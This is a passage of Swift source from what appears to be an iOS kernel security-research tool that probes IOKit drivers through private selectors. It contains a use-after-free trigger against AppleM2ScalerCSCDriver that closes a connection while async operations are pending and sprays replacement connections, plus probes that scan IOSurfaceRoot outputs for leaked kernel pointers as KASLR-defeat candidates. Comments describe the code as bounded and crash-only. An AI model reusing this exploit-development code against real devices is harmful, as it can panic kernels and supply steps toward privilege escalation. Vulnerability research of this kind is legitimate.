                var sub = [UInt8](repeating: 0, count: 0x1b0)
                withUnsafeBytes(of: srcID) { sub.replaceSubrange(0..<4, with: $0) }
                withUnsafeBytes(of: dstID) { sub.replaceSubrange(4..<8, with: $0) }
                var asyncFlag: UInt64 = asyncSubmit ? 1 : 0
                withUnsafeBytes(of: &asyncFlag) { sub.replaceSubrange(8..<16, with: $0) }
                var sOut = [UInt64](repeating: 0, count: 1)
                var sOutCnt: UInt32 = 0
                var stOutCnt = 0
                let kr = sub.withUnsafeBytes { sb -> Int32 in
                    call(conn, 1, nil, 0, sb.baseAddress, sub.count,
                         &sOut, &sOutCnt, nil, &stOutCnt)
                }
                lines.append(String(format: "  sel1 sync kr=0x%08x", UInt32(bitPattern: kr)))
            } else {
                lines.append("  IOSurfaceCreate failed")
            }
            leak("sel11 after-sync")
        }
        leak("sel11 pass2")
        return lines.joined(separator: "\n") + "\n"
    }

    /// Exercise the non-null IOSurfaceAccelerator property path used by the
    /// scaler client parser. This is a bounded diagnostic: it uses ordinary
    /// 64x64 BGRA surfaces, records the return code and destination canary,
    /// and never supplies kernel addresses or attempts privilege changes.
    private func cmdScalerProps(args: [String]) -> String {
        let stage = args.first?.lowercased()
        var out = ["scalerprops — bounded non-null IOSurfaceAccelerator properties uid=\(getuid())"]
        let fwPath = "/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator"
        guard let fw = dlopen(fwPath, RTLD_LAZY) else {
            return out.joined(separator: "\n") + "\n  dlopen failed\n"
        }
        defer { dlclose(fw) }
        guard let pCreate = dlsym(fw, "IOSurfaceAcceleratorCreate"),
              let pTransfer = dlsym(fw, "IOSurfaceAcceleratorTransferSurface") else {
            return out.joined(separator: "\n") + "\n  required symbols unavailable\n"
        }
        typealias CreateFn = @convention(c) (
            OpaquePointer?, UInt32, UnsafeMutablePointer<OpaquePointer?>?
        ) -> Int32
        typealias TransferFn = @convention(c) (
            OpaquePointer, OpaquePointer, OpaquePointer, CFDictionary?,
            UnsafeMutablePointer<OpaquePointer?>?
        ) -> Int32
        let create = unsafeBitCast(pCreate, to: CreateFn.self)
        let transfer = unsafeBitCast(pTransfer, to: TransferFn.self)
        var rawAccel: OpaquePointer? = nil
        let createKR = create(nil, 0, &rawAccel)
        out.append(String(format: "  create kr=0x%08x", UInt32(bitPattern: createKR)))
        guard createKR == 0, let accel = rawAccel else { return out.joined(separator: "\n") + "\n" }
        if stage == "create" { return out.joined(separator: "\n") + "\n" }

        // Use the same raw IOSurface entry points as the existing scaler
        // control path below. The Swift IOSurfaceRef wrappers can trap when
        // a private-framework call is made from the sandboxed helper.
        guard let sfw = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY),
              let pSurfaceCreate = dlsym(sfw, "IOSurfaceCreate"),
              let pSurfaceLock = dlsym(sfw, "IOSurfaceLock"),
              let pSurfaceUnlock = dlsym(sfw, "IOSurfaceUnlock"),
              let pSurfaceBase = dlsym(sfw, "IOSurfaceGetBaseAddress") else {
            return out.joined(separator: "\n") + "\n  IOSurface symbols unavailable\n"
        }
        defer { dlclose(sfw) }
        typealias SurfaceCreateFn = @convention(c) (CFDictionary) -> Unmanaged<CFTypeRef>?
        typealias SurfaceLockFn = @convention(c) (UnsafeMutableRawPointer?, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias SurfaceBaseFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        let surfaceCreate = unsafeBitCast(pSurfaceCreate, to: SurfaceCreateFn.self)
        let surfaceLock = unsafeBitCast(pSurfaceLock, to: SurfaceLockFn.self)
        let surfaceUnlock = unsafeBitCast(pSurfaceUnlock, to: SurfaceLockFn.self)
        let surfaceBase = unsafeBitCast(pSurfaceBase, to: SurfaceBaseFn.self)
        var keptSurfaces: [CFTypeRef] = []

        func makeSurface(_ fill: UInt8) -> UnsafeMutableRawPointer? {
            let props: [String: Any] = [
                "IOSurfaceWidth": 64, "IOSurfaceHeight": 64,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfacePixelFormat": 1111970369,
                "IOSurfaceAllocSize": 0x4000,
            ]
            guard let ref = surfaceCreate(props as CFDictionary)?.takeRetainedValue() else { return nil }
            keptSurfaces.append(ref)
            let ptr = Unmanaged.passUnretained(ref).toOpaque()
            var seed: UInt32 = 0
            _ = surfaceLock(ptr, 0, &seed)
            if let base = surfaceBase(ptr) { memset(base, Int32(fill), 0x4000) }
            _ = surfaceUnlock(ptr, 0, &seed)
            return ptr
        }

        func u32(_ value: UInt32, _ bytes: inout [UInt8], _ offset: Int) {
            bytes[offset] = UInt8(truncatingIfNeeded: value)
            bytes[offset + 1] = UInt8(truncatingIfNeeded: value >> 8)
            bytes[offset + 2] = UInt8(truncatingIfNeeded: value >> 16)
            bytes[offset + 3] = UInt8(truncatingIfNeeded: value >> 24)
        }

        func commItem(_ first: UInt32, _ firstAux: UInt32,
                      _ second: UInt32, _ secondAux: UInt32) -> Data {
            var bytes = [UInt8](repeating: 0, count: 0x28)
            u32(first, &bytes, 0)
            u32(firstAux, &bytes, 0x10)
            u32(second, &bytes, 0x14)
            u32(secondAux, &bytes, 0x20)
            return Data(bytes)
        }

        let bins8 = (0..<8).map { NSNumber(value: $0) }
        let bins9 = (0..<9).map { NSNumber(value: $0) }
        let cases: [(String, [String: Any]?)] = [
            ("nil-properties", nil),
            ("dither-0", ["DitherControl": NSNumber(value: 0)]),
            ("dither-3", ["DitherControl": NSNumber(value: 3)]),
            ("dither-4", ["DitherControl": NSNumber(value: 4)]),
            ("hist-bins-8", [
                "HistogramBinMode": NSNumber(value: 2),
                "HistogramPixelBins": bins8,
            ]),
            ("hist-bins-9", [
                "HistogramBinMode": NSNumber(value: 2),
                "HistogramPixelBins": bins9,
            ]),
            ("comm-type3-zero", [
                "IOSurfaceAcceleratorCommApi": [commItem(3, 0, 0, 0)],
            ]),
            ("comm-type3-max", [
                "IOSurfaceAcceleratorCommApi": [commItem(3, UInt32.max, 3, UInt32.max)],
            ]),
            ("comm-five-entries", [
                "IOSurfaceAcceleratorCommApi": [
                    commItem(0, 0, 0, 0), commItem(1, 0, 1, 0),
                    commItem(2, 0, 2, 0), commItem(3, 0x1008, 3, 0x1008),
                    commItem(4, 0x9008, 3, 0x1008),
                ],
            ]),
        ]

        for (name, propertyMap) in cases {
            if let stage, stage.hasPrefix("case:"), stage != "case:\(name)" { continue }
            guard let srcPtr = makeSurface(0x41), let dstPtr = makeSurface(0xcc) else {
                out.append("  \(name): surface allocation failed")
                continue
            }
            if stage == "surface" {
                out.append("  surface setup ok")
                return out.joined(separator: "\n") + "\n"
            }
            var propertyRef: CFDictionary? = nil
            var keptDictionary: NSDictionary? = nil
            if let propertyMap {
                // Keep a concrete ObjC dictionary alive for the duration of
                // the SPI call; passing a Swift-native bridged dictionary
                // directly can fault inside the private parser.
                let objcDictionary = NSDictionary(dictionary: propertyMap)
                keptDictionary = objcDictionary
                propertyRef = objcDictionary as CFDictionary
            }
            let kr = transfer(accel, OpaquePointer(srcPtr), OpaquePointer(dstPtr), propertyRef, nil)
            _ = keptDictionary
            if stage == "transfer" {
                out.append(String(format: "  first transfer kr=0x%08x", UInt32(bitPattern: kr)))
                return out.joined(separator: "\n") + "\n"
            }
            var seed: UInt32 = 0
            _ = surfaceLock(dstPtr, 0, &seed)
            guard let rawBase = surfaceBase(dstPtr) else {
                _ = surfaceUnlock(dstPtr, 0, &seed)
                out.append("  \(name) surface base unavailable")
                continue
            }
            let base = rawBase.assumingMemoryBound(to: UInt8.self)
            var sourceByteCount = 0
            var canaryCount = 0
            for i in 0..<0x4000 {
                if base[i] == 0x41 { sourceByteCount += 1 }
                if base[i] == 0xcc { canaryCount += 1 }
            }
            _ = surfaceUnlock(dstPtr, 0, &seed)
            let paddedName = name.padding(toLength: 18, withPad: " ", startingAt: 0)
            out.append("  \(paddedName) kr=0x\(String(format: "%08x", UInt32(bitPattern: kr))) src-bytes=\(sourceByteCount) dst-canary=\(canaryCount)/16384")
        }
        out.append("  oracle: return codes and canary changes only; no kernel-memory claim")
        return out.joined(separator: "\n") + "\n"
    }

    /// scalertear — AppleM2Scaler scheduler UAF crash-only test.
    /// Opens a client, queues sel-10 (state setup) + sel-1 async (scheduler op),
    /// then closes immediately. If the pending async op accesses the freed
    /// scheduler object before returning, the kernel panics — confirming the UAF.
    /// Oracle: kernel panic at 0xfffffff008d0XXXX (AppleM2ScalerCSCDriver).
    /// Survived run = async path completed synchronously OR timing not hit.
    private func cmdScalerTear(args: [String]) -> String {
        var out = ["scalertear — AppleM2Scaler scheduler UAF (crash-only test)"]
        let iters = args.first.flatMap { Int($0) } ?? 1
        let markerProbe = args.contains("markerprobe")
        out.append("  iters=\(iters)")
        if markerProbe {
            out.append("  mode=marker-only (no async submissions)")
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "scalertear: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fRel   = dlsym(kit, "IOObjectRelease"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fCM    = dlsym(kit, "IOConnectCallMethod") else {
            return "scalertear: IOKit symbols missing\n"
        }
        let ioMatch  = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet    = unsafeBitCast(fGet,   to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen   = unsafeBitCast(fOpen,  to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose  = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let ioRel    = unsafeBitCast(fRel,   to: (@convention(c) (UInt32) -> Int32).self)
        let task     = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callM = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("AppleM2ScalerCSCDriver") else {
            return "scalertear: IOServiceMatching failed\n"
        }
        let svc = ioGet(0, dict)
        guard svc != 0 else {
            return "scalertear: AppleM2ScalerCSCDriver not found\n"
        }
        defer { _ = ioRel(svc) }

        let surfaceProps: [AnyHashable: Any] = [
            kIOSurfaceWidth: 32,
            kIOSurfaceHeight: 32,
            kIOSurfaceBytesPerElement: 4,
            kIOSurfacePixelFormat: 0x42475241
        ]
        guard let srcSurface = IOSurfaceCreate(surfaceProps as CFDictionary),
              let dstSurface = IOSurfaceCreate(surfaceProps as CFDictionary) else {
            return "scalertear: IOSurfaceCreate failed\n"
        }
        let srcID = IOSurfaceGetID(srcSurface)
        let dstID = IOSurfaceGetID(dstSurface)
        var baseline = [UInt8](repeating: 0, count: 0x1b0)
        withUnsafeBytes(of: srcID) { baseline.replaceSubrange(0..<4, with: $0) }
        withUnsafeBytes(of: dstID) { baseline.replaceSubrange(4..<8, with: $0) }

        func callMethod(_ conn: UInt32, selector: UInt32,
                        scalars: [UInt64], structure: inout [UInt8]) -> Int32 {
            var scalarOut = [UInt64](repeating: 0, count: 1)
            var scalarOutCount: UInt32 = 0
            var structOutCount = 0
            return scalars.withUnsafeBufferPointer { scalarBuf in
                structure.withUnsafeBytes { structBuf in
                    callM(conn, selector, scalarBuf.baseAddress,
                          UInt32(scalars.count), structBuf.baseAddress,
                          structure.count, &scalarOut, &scalarOutCount,
                          nil, &structOutCount)
                }
            }
        }

        for iteration in 1...max(1, iters) {
            out.append("  --- iter \(iteration) ---")
            var conn: UInt32 = 0
            let openKr = ioOpen(svc, task, 0, &conn)
            guard openKr == 0, conn != 0 else {
                out.append(String(format: "  open kr=0x%08x — aborting", UInt32(bitPattern: openKr)))
                break
            }
            out.append(String(format: "  open: kr=0 conn=0x%x", conn))

            // Establish the ordinary synchronous path before creating
            // scheduler-owned async entries.
            var syncS1 = baseline
            var syncFlag: UInt64 = 0
            withUnsafeBytes(of: &syncFlag) { syncS1.replaceSubrange(8..<16, with: $0) }
            let krSync = callMethod(conn, selector: 1, scalars: [], structure: &syncS1)
            out.append(String(format: "  sel-1 sync: kr=0x%08x", UInt32(bitPattern: krSync)))

            if markerProbe {
                // The public 26.4 PoC relies on arbitrary 32-bit selector-10
                // markers.  24A446 was previously assumed to accept only
                // small state values, so test the exact public markers before
                // attempting any teardown sequence.
                var dead = [UInt8](repeating: 0, count: 0x18)
                var deadMarker: UInt32 = 0xDEAD0001
                withUnsafeBytes(of: &deadMarker) { dead.replaceSubrange(0..<4, with: $0) }
                let krDead = callMethod(conn, selector: 10, scalars: [0, 0, 0], structure: &dead)
                out.append(String(format: "  public victim marker 0xDEAD0001: kr=0x%08x", UInt32(bitPattern: krDead)))
                _ = ioClose(conn)

                var replacement: UInt32 = 0
                let openReplacement = ioOpen(svc, task, 0, &replacement)
                guard openReplacement == 0, replacement != 0 else {
                    out.append(String(format: "  replacement open: kr=0x%08x", UInt32(bitPattern: openReplacement)))
                    continue
                }
                var beef = [UInt8](repeating: 0, count: 0x18)
                var beefMarker: UInt32 = 0xBEEF0002
                withUnsafeBytes(of: &beefMarker) { beef.replaceSubrange(0..<4, with: $0) }
                let krBeef = callMethod(replacement, selector: 10, scalars: [0, 0, 0], structure: &beef)
                out.append(String(format: "  public spray marker 0xBEEF0002: kr=0x%08x", UInt32(bitPattern: krBeef)))
                _ = ioClose(replacement)
                continue
            }

            // sel-10: three scalar inputs plus a 0x18-byte structure. The
            // 24A446 handler accepts only state values 0...3 in the first
            // word; the public DEAD/BEEF markers are rejected on this build.
            // Keep two valid states so replacement reuse remains observable.
            var s10 = [UInt8](repeating: 0, count: 0x18)
            var victimMarker: UInt32 = 0
            withUnsafeBytes(of: &victimMarker) { s10.replaceSubrange(0..<4, with: $0) }
            let kr10 = callMethod(conn, selector: 10, scalars: [0, 0, 0], structure: &s10)
            out.append(String(format: "  sel-10: kr=0x%08x state=0", UInt32(bitPattern: kr10)))

            // sel-1: the public ABI uses the same 0x1b0 structure, with the
            // async flag at +0x8 and the IOSurface IDs at +0/+0x4.
            var asyncFlag: UInt64 = 1
            var victimSubmitted = 0
            for _ in 0..<50 {
                var s1 = baseline
                withUnsafeBytes(of: &asyncFlag) { s1.replaceSubrange(8..<16, with: $0) }
                let kr1 = callMethod(conn, selector: 1, scalars: [], structure: &s1)
                if kr1 == 0 { victimSubmitted += 1 }
            }
            out.append("  sel-1 async: \(victimSubmitted)/50 submitted")

            // CLOSE IMMEDIATELY — frees scheduler while op may still hold stale ptr
            _ = ioClose(conn)
            out.append("  close: done — scheduler freed")

            // Replacement connections, not generic Foundation allocations,
            // are the relevant spray: selector 10 places state=1 in the
            // same per-client field that the stale scheduler entry reads.
            var spray: [UInt32] = []
            for _ in 0..<50 {
                var replacement: UInt32 = 0
                guard ioOpen(svc, task, 0, &replacement) == 0, replacement != 0 else { continue }
                spray.append(replacement)
                var sprayS10 = [UInt8](repeating: 0, count: 0x18)
                var sprayMarker: UInt32 = 1
                withUnsafeBytes(of: &sprayMarker) { sprayS10.replaceSubrange(0..<4, with: $0) }
                _ = callMethod(replacement, selector: 10, scalars: [0, 0, 0], structure: &sprayS10)
            }
            out.append("  spray: \(spray.count)/50 replacement connections state=1")

            // Keep replacement operations active while the operator drives a
            // normal compositor/scaler scheduling cycle. This remains a
            // crash/UAF reachability probe; it does not interpret the marker
            // as a kernel pointer or attempt credential modification.
            var submitted = 0
            for round in 0..<100 {
                for replacement in spray {
                    var sprayS1 = baseline
                    withUnsafeBytes(of: &asyncFlag) { sprayS1.replaceSubrange(8..<16, with: $0) }
                    let kr = callMethod(replacement, selector: 1, scalars: [], structure: &sprayS1)
                    if kr == 0 { submitted += 1 }
                }
                if round % 10 == 0 { out.append("  scheduler pressure round \(round)/100") }
                usleep(100_000)
            }
            out.append("  spray async submissions: \(submitted)")
            out.append("  trigger: drive a normal SpringBoard/scaler update now")
            usleep(5_000_000)
            for replacement in spray { _ = ioClose(replacement) }
        }

        out.append("  survived — no panic in scalertear run")
        return out.joined(separator: "\n") + "\n"
    }

    /// Pinned probes across the largest post-census surfaces (no panic-hunt races).
    private func cmdSurfHunt(args: [String]) -> String {
        _ = args
        var out = ["surfhunt: pinned non-destructive IOKit battery [O shapes from 24A446 KC]"]
        out.append("")
        out.append("--- AppleCLCD2 (IMF client) ---")
        out.append(cmdCLCDFuzz(args: []))
        out.append("--- AppleM2ScalerCSCDriver ---")
        out.append(cmdScalerFuzz(args: []))
        out.append("--- H1xANELoadBalancer type 1 ---")
        out.append(cmdANEFuzz(args: []))
        out.append("--- IOSurfaceRoot sel 19 + 17 (table A) ---")
        out.append(cmdIOSCall(args: ["19", "pin", "st=24"]))
        out.append(cmdIOSCall(args: ["17", "pin", "async"]))
        return out.joined(separator: "\n") + "\n"
    }

    // MARK: - iosleak6: IOSurfaceRoot sel 6 (create_surface_fast_path) output scan [O KC 24A446]
    // sel 6 fn @ 0xfffffff009c5f424 → handler @ 0xfffffff009c62478 (SurfaceRootUserClient.cpp)
    // Input: st=32 — 8-byte parent handle + 6×u32 (BytesPerRow,BytesPerElement,Width,Height,PixelFormat,AllocSize)
    // Output: sto=3176 — full surface descriptor; scan for kernel-range pointers (KASLR defeat candidate)
    private func cmdIOSLeak6(args: [String]) -> String {
        let width: UInt32 = args.count > 0 ? (UInt32(args[0]) ?? 128) : 128
        let height: UInt32 = args.count > 1 ? (UInt32(args[1]) ?? 128) : 128
        let pixFmt: UInt32 = 0x42475241  // 'BGRA'
        let bpe: UInt32 = 4
        let bpr: UInt32 = width * bpe
        let allocSz: UInt32 = bpr * height

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "iosleak6: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "iosleak6: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callFn = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("IOSurfaceRoot") else { return "iosleak6: matching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "iosleak6: IOSurfaceRoot not found\n" }
        var conn: UInt32 = 0
        guard ioOpen(svc, task, 0, &conn) == 0, conn != 0 else { return "iosleak6: open failed\n" }
        defer { _ = ioClose(conn) }

        // Build 32-byte input struct: 8-byte parent (0) + 6×u32
        // Field order [O 24A446 handler disasm 0x...62560-62620 + string dump @0xfffffff0078a2000]:
        //   +8 Width, +12 Height, +16 PixelFormat, +20 BytesPerElement, +24 BytesPerRow, +28 AllocSize
        var inBuf = [UInt8](repeating: 0, count: 32)
        // parent handle at bytes 0-7: 0 (no parent)
        func writeU32(_ v: UInt32, at off: Int) {
            inBuf[off+0] = UInt8(v & 0xff); inBuf[off+1] = UInt8((v >> 8) & 0xff)
            inBuf[off+2] = UInt8((v >> 16) & 0xff); inBuf[off+3] = UInt8((v >> 24) & 0xff)
        }
        writeU32(width,     at: 8)   // IOSurfaceWidth
        writeU32(height,    at: 12)  // IOSurfaceHeight
        writeU32(pixFmt,    at: 16)  // IOSurfacePixelFormat
        writeU32(bpe,       at: 20)  // IOSurfaceBytesPerElement
        writeU32(bpr,       at: 24)  // IOSurfaceBytesPerRow
        writeU32(allocSz,   at: 28)  // IOSurfaceAllocSize

        var outBuf = [UInt8](repeating: 0xab, count: 3176)  // pre-fill with sentinel
        var outSz = 3176
        var outScalars = [UInt64](repeating: 0, count: 1)
        var outScalarCnt: UInt32 = 0
        let kr = inBuf.withUnsafeBytes { src in
            outBuf.withUnsafeMutableBytes { dst -> Int32 in
                callFn(conn, 6, nil, 0, src.baseAddress!, 32,
                       &outScalars, &outScalarCnt, dst.baseAddress!, &outSz)
            }
        }

        var lines = ["iosleak6 — IOSurfaceRoot sel 6 (create_surface_fast_path) [O KC 24A446]",
                     "  input: width=\(width) height=\(height) pixFmt=0x\(String(pixFmt, radix: 16)) bpr=\(bpr) allocSz=\(allocSz)",
                     String(format: "  kr=0x%08x  outSz=%d", UInt32(bitPattern: kr), outSz)]

        if kr != 0 {
            lines.append("  → selector returned error; no output data")
            lines.append("  note: kr=0xe00002bd=kIOReturnNoMemory if parent handle or dims invalid")
            lines.append("        try: iosleak6 128 128 (default) or iosleak6 64 64")
            return lines.joined(separator: "\n") + "\n"
        }

        // Scan output for 64-bit kernel-range values
        let kernLo: UInt64 = 0xfffffff000000000
        let kernHi: UInt64 = 0xffffffff_ffffffff
        var ptrs: [(offset: Int, value: UInt64)] = []
        var nonZero = 0
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v != 0 { nonZero += 1 }
            if v >= kernLo && v <= kernHi { ptrs.append((i, v)) }
        }
        lines.append("  output: \(outSz) bytes, non-zero u64s=\(nonZero), kernel-range ptrs=\(ptrs.count)")
        if !ptrs.isEmpty {
            lines.append("  ** KERNEL POINTER LEAK [O] — KASLR defeat candidate **")
            for (off, v) in ptrs.prefix(16) {
                lines.append(String(format: "    [+0x%03x] 0x%016x", off, v))
            }
        } else {
            lines.append("  no kernel-range pointers in output — output may be zeroed by IOKit")
        }
        // Dump every non-zero u64 with offset (candidate surface-ID hunt for sel 34)
        lines.append("  all non-zero u64s:")
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v != 0 {
                lines.append(String(format: "    [+0x%03x] 0x%016x", i, v))
            }
        }
        // Print first 128 bytes as hex for manual inspection
        lines.append("  first 128 bytes of output:")
        let dumpLen = min(128, outSz)
        for row in stride(from: 0, to: dumpLen, by: 16) {
            let end = min(row + 16, dumpLen)
            let hex = outBuf[row..<end].map { String(format: "%02x", $0) }.joined(separator: " ")
            lines.append(String(format: "    %03x: %@", row, hex))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - ios34: IOSurfaceRoot sel 34 — scalar in → 3176-byte descriptor out
    // fn @ 0xfffffff009c60130 [O]. 0xe00002bf with scalar=0 → content-gated. Probe scalar.
    private func cmdIOS34(args: [String]) -> String {
        let arg = args.first ?? "auto"
        var scalar: UInt64 = 0
        if arg != "auto" {
            var s = arg
            var base = 10
            if s.hasPrefix("0x") || s.hasPrefix("0X") { s = String(s.dropFirst(2)); base = 16 }
            scalar = UInt64(s, radix: base) ?? 0
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "ios34: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "ios34: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callFn = unsafeBitCast(fCM, to: CMFn.self)

        // Official-API create: IOSurfaceCreate + IOSurfaceGetID (public, no entitlements).
        // [O] IOSurfaceID is uint32 — matches sel34 thunk taking low32 of scalar.
        guard let surfKit = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY),
              let fCreate = dlsym(surfKit, "IOSurfaceCreate"),
              let fGetID = dlsym(surfKit, "IOSurfaceGetID") else {
            return "ios34: dlopen IOSurface / dlsym create/getid failed\n"
        }
        typealias CFCreateFn = @convention(c) (CFDictionary) -> Unmanaged<CFTypeRef>?
        typealias GetIDFn = @convention(c) (CFTypeRef) -> UInt32
        let createFn = unsafeBitCast(fCreate, to: CFCreateFn.self)
        let getIDFn = unsafeBitCast(fGetID, to: GetIDFn.self)
        let props: CFDictionary = [
            "IOSurfaceWidth": 64,
            "IOSurfaceHeight": 64,
            "IOSurfacePixelFormat": 0x42475241,
            "IOSurfaceBytesPerElement": 4,
            "IOSurfaceBytesPerRow": 256,
            "IOSurfaceAllocSize": 16384,
        ] as CFDictionary
        guard let cfRef = createFn(props as CFDictionary)?.takeRetainedValue() else {
            return "ios34: IOSurfaceCreate returned nil\n"
        }
        let officialID = getIDFn(cfRef)
        if arg == "auto" { scalar = UInt64(officialID) }

        guard let dict = ioMatch("IOSurfaceRoot") else { return "ios34: matching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "ios34: IOSurfaceRoot not found\n" }
        var conn: UInt32 = 0
        guard ioOpen(svc, task, 0, &conn) == 0, conn != 0 else { return "ios34: open failed\n" }
        defer { _ = ioClose(conn) }

        func ioTag(_ kr: Int32) -> String { String(format: "0x%08x", UInt32(bitPattern: kr)) }

        // Prime UC state: sel 6 create_surface_fast_path first on THIS connection.
        // [I] sel34 handler needs UC+0xF8 (parent/attached surface) non-null; fresh UC → unconditional
        // 0xe00002bf from 0xfffffff009c7017c before any ID lookup. Create to populate UC state.
        var primeBuf = [UInt8](repeating: 0, count: 32)
        func pw(_ v: UInt32, at off: Int) {
            primeBuf[off+0] = UInt8(v & 0xff); primeBuf[off+1] = UInt8((v >> 8) & 0xff)
            primeBuf[off+2] = UInt8((v >> 16) & 0xff); primeBuf[off+3] = UInt8((v >> 24) & 0xff)
        }
        let pw64: UInt32 = 64
        pw(pw64, at: 8); pw(pw64, at: 12); pw(0x42475241, at: 16)  // W,H,'BGRA'
        pw(4, at: 20)                                              // BPE
        pw(64 * 4, at: 24)                                         // BPR
        pw(64 * 4 * 64, at: 28)                                    // AllocSize
        var primeOut = [UInt8](repeating: 0, count: 3176)
        var primeOutSz = 3176
        var primeKr: Int32 = 0
        primeBuf.withUnsafeBytes { src in
            primeOut.withUnsafeMutableBytes { dst in
                primeKr = callFn(conn, 6, nil, 0, src.baseAddress!, 32,
                                 nil, nil, dst.baseAddress!, &primeOutSz)
            }
        }

        var outBuf = [UInt8](repeating: 0xab, count: 3176)
        var outSz = 3176
        var outScalars = [UInt64](repeating: 0, count: 2)
        var outScalarCnt: UInt32 = 0
        let kr: Int32 = withUnsafePointer(to: scalar) { sp in
            outBuf.withUnsafeMutableBytes { dst -> Int32 in
                callFn(conn, 34, sp.advanced(by: 0), 1, nil, 0,
                       &outScalars, &outScalarCnt, dst.baseAddress!, &outSz)
            }
        }

        var lines = ["ios34 — IOSurfaceRoot sel 34 [O fn 0xfffffff009c60130]",
                     "  official surface ID (IOSurfaceGetID)=\(officialID)",
                     String(format: "  prime(sel6 create)=%@", ioTag(primeKr)),
                     String(format: "  scalar=0x%016x  kr=%@  outSz=%d scalarOut=%d(as u32: 0x%08x)",
                            scalar, ioTag(kr), outSz, outScalarCnt, outScalars.first.map { UInt32(truncatingIfNeeded: $0) } ?? 0)]
        if kr != 0 {
            return lines.joined(separator: "\n") + "\n"
        }
        let kernLo: UInt64 = 0xfffffff000000000
        var kernHits = 0
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v >= kernLo { kernHits += 1 }
        }
        lines.append("  kernel-range ptrs=\(kernHits); non-zero u64s:")
        var nz = 0
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
